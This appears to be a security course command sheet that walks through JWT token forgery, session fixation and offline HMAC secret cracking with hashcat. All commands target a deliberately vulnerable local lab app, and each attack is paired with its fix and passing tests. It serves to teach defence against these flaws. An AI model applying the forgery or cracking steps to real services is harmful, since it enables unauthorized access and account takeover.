# Week 21 · Command sheet: 12 commands, decoded

> Interactive version: [`visual-lesson.html`](visual-lesson.html). Lab use only.

## 🟩 Basic

### 1 · Start the app

**Terminal 1, in the week's demo folder**

```bash
uvicorn app:app --host 127.0.0.1 --port 8021
```

| Part | What it does |
|---|---|
| `uvicorn` | the server that runs a FastAPI app |
| `app:app` | file app.py, object app |
| `--host 127.0.0.1` | listen on this machine only. Never 0.0.0.0 for this app |
| `--port` | where it waits |

<details><summary>Output</summary>

```text
INFO:     Uvicorn running on http://127.0.0.1:8021 (Press CTRL+C to quit)
```

</details>

> [!NOTE]
> Caution: the app is deliberately vulnerable. Set up the virtual environment first (02-lab.md).

### 2 · Get a weak token

**Terminal 2, with the lab app running (see Start the app)**

```bash
curl -s -X POST http://127.0.0.1:8021/vuln/token
```

| Part | What it does |
|---|---|
| `token` | header.claims.signature |

<details><summary>Output</summary>

```text
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbGljZSIsInJvbGUiOiJ1c2VyIn0.qg1tpU84YlBF_DL_A2eAaGeC-azOwrtmS3cT8ayPt9I"}
```

</details>

### 3 · Read its claims

**Terminal 2, with the lab app running (see Start the app)**

```bash
curl -s -X POST http://127.0.0.1:8021/safe/token | cut -d. -f2 | python3 -c 'import sys,base64; p=sys.stdin.read().strip(); print(base64.urlsafe_b64decode(p+"="*(-len(p)%4)).decode())'
```

| Part | What it does |
|---|---|
| `cut -d. -f2` | take the second part |
| `urlsafe_b64decode` | undo the encoding |
| `=` | padding the token format leaves out |

<details><summary>Output</summary>

```text
{"sub":"alice","role":"user","iss":"lab","aud":"lab-api","iat":1798594782,"exp":1798595082}
```

</details>

### 4 · Ordinary user at the admin door

**Terminal 2, with the lab app running (see Start the app)**

```bash
TOKEN=$(curl -s -X POST http://127.0.0.1:8021/vuln/token | cut -d'"' -f4)
curl -s -w '  [%{http_code}]' -H "Authorization: Bearer $TOKEN" http://127.0.0.1:8021/vuln/admin
```

| Part | What it does |
|---|---|
| `Authorization: Bearer` | the usual place for a token |
| `403` | role is user |

<details><summary>Output</summary>

```text
{"detail":"admins only"}  [403]
```

</details>

## 🟦 Medium

### 5 · Forge your own (your lab only)

**Terminal 2, with the lab app running (see Start the app)**

```bash
TOKEN=$(python3 -c 'import jwt; print(jwt.encode({"sub":"mallory","role":"admin"},"not-the-real-key-not-the-real-key",algorithm="HS256"))')
curl -s -H "Authorization: Bearer $TOKEN" http://127.0.0.1:8021/vuln/admin; echo
curl -s -H "Authorization: Bearer $TOKEN" http://127.0.0.1:8021/safe/admin
```

| Part | What it does |
|---|---|
| `jwt.encode` | build a token with a key you made up |
| `HS256` | shared-secret signature |
| `/safe/admin` | verifies it |

<details><summary>Output</summary>

```text
{"welcome":"mallory"}
{"detail":"rejected: InvalidSignatureError"}
```

</details>

### 6 · Get a session before login

**Terminal 2, with the lab app running (see Start the app)**

```bash
curl -s http://127.0.0.1:8021/visit
```

| Part | What it does |
|---|---|
| `session` | anonymous id |

<details><summary>Output</summary>

```text
{"session":"g7KQnTGcn_TI4bNZTaZkmw"}
```

</details>

### 7 · Weak login keeps the id

**Terminal 2, with the lab app running (see Start the app)**

```bash
S=$(curl -s http://127.0.0.1:8021/visit | cut -d'"' -f4)
curl -s -X POST "http://127.0.0.1:8021/vuln/login?session=$S" >/dev/null
curl -s "http://127.0.0.1:8021/whoami?session=$S"
```

| Part | What it does |
|---|---|
| `$S` | the id the attacker already knows |
| `>/dev/null` | discard the output |

<details><summary>Output</summary>

```text
{"you_are":"alice"}
```

</details>

> [!NOTE]
> Ids in the URL keep the demo short. Real applications put them in cookies.

### 8 · Safe login changes it

**Terminal 2, with the lab app running (see Start the app)**

```bash
S=$(curl -s http://127.0.0.1:8021/visit | cut -d'"' -f4)
curl -s -X POST "http://127.0.0.1:8021/safe/login?session=$S" >/dev/null
curl -s -w '  [%{http_code}]' "http://127.0.0.1:8021/whoami?session=$S"
```

| Part | What it does |
|---|---|
| `401` | the old id is worthless |

<details><summary>Output</summary>

```text
{"detail":"not logged in"}  [401]
```

</details>

## 🟪 Advanced

### 9 · Look at token times

**Terminal 2, with the lab app running (see Start the app)**

```bash
curl -s -X POST http://127.0.0.1:8021/safe/token | cut -d. -f2 | python3 -c 'import sys,base64,json; p=sys.stdin.read().strip(); d=json.loads(base64.urlsafe_b64decode(p+"="*(-len(p)%4))); print("lifetime seconds:", d["exp"]-d["iat"])'
```

| Part | What it does |
|---|---|
| `iat` | issued at |
| `exp` | expires at |

<details><summary>Output</summary>

```text
lifetime seconds: 300
```

</details>

### 10 · Find unverified decoding

**In the week folder**

```bash
grep -n 'verify_signature' demo/app.py
```

| Part | What it does |
|---|---|
| `verify_signature: False` | the line to hunt for in reviews |

<details><summary>Output</summary>

```text
33:        claims = jwt.decode(token, options={"verify_signature": False})   # reads, never checks
```

</details>

### 11 · Why a weak secret matters

**On your own token only**

```bash
hashcat -m 16500 token.txt wordlist.txt
```

| Part | What it does |
|---|---|
| `-m 16500` | hash type for JWT |
| `token.txt` | a token from this lab |
| `wordlist.txt` | guesses to try |

> [!NOTE]
> A guessable HMAC secret can be found offline, so use long random keys. Not run when this lesson was built.

### 12 · Run the proof tests

**In the week folder**

```bash
cd demo && python3 -B test_app.py
```

| Part | What it does |
|---|---|
| `test_app.py` | shows each flaw under /vuln/ and the fix under /safe/ |
| `-B` | do not write cache files |

<details><summary>Output</summary>

```text
PASS vuln admin accepts a forged token
PASS safe admin rejects it
PASS vuln login keeps the old id
PASS safe login changes the id
PASS logout really ends it
```

</details>

---

Command outputs were captured from this week's lab app running on 127.0.0.1 where the lesson was built, not on your machine. Random values such as tokens will differ.
